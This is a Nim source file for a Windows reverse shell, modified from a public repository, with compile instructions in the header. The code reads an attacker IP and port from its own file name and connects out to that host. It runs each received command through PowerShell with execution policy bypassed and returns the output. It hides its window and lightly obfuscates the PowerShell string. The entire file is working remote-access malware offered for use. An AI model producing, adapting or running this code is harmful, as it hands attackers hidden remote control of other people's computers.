#[
Orignal: https://github.com/Sn1r/Nim-Reverse-Shell
Modifier: uk4shafarooq
==================================================================================
+ File name as args. (rev_127.0.0.1_9001.exe -> would connect to 127.0.0.1 @ 9001)
+ PowerShell instead of cmd.exe
- Some var names changed
+ Prompt Fixes. (PS C:\Users\Skidman\Desktop>)
==================================================================================
Compile: nim c -d:mingw --app:gui RimNhell.nim; mv RimNhell.exe rim_192.168.100.10_9001.exe
]#

import net, os, osproc, strutils

proc exe(c: string): string =
  result = execProcess("powers" & "hell -ep bypass -nologo " & c, options={poUsePath, poStdErrToStdOut, poEvalCommand, poDaemon})

let
  fn = getAppFilename().splitFile().name
  prt = fn.split('_')

if prt.len != 3:
  echo "[!] Error: File name format is wrong, rename file to rev_IP_PORT.exe"
  quit()

let
  v1 = prt[1]
  v2 = prt[2]

var
  v = newSocket()
  s4 = "Exiting.."
  s5 = "cd"
  s6 = "C:\\"

try:
  v.connect(v1, Port(parseInt(v2)))

  while true:
    v.send("PS " & os.getCurrentDir() & "> ")
    let cmd = v.recvLine()
    if cmd == "exit":
      v.send(s4)
      break

    if cmd.strip() == s5:
      os.setCurrentDir(s6)
    elif cmd.strip().startswith(s5):
      let d = cmd.strip().split(' ')[1]
      try:
        os.setCurrentDir(d)
      except OSError as b:
        v.send(repr(b) & "\n")
        continue
    else:
      let r = exe(cmd)
      v.send(r)

except:
  raise
finally:
  v.close()
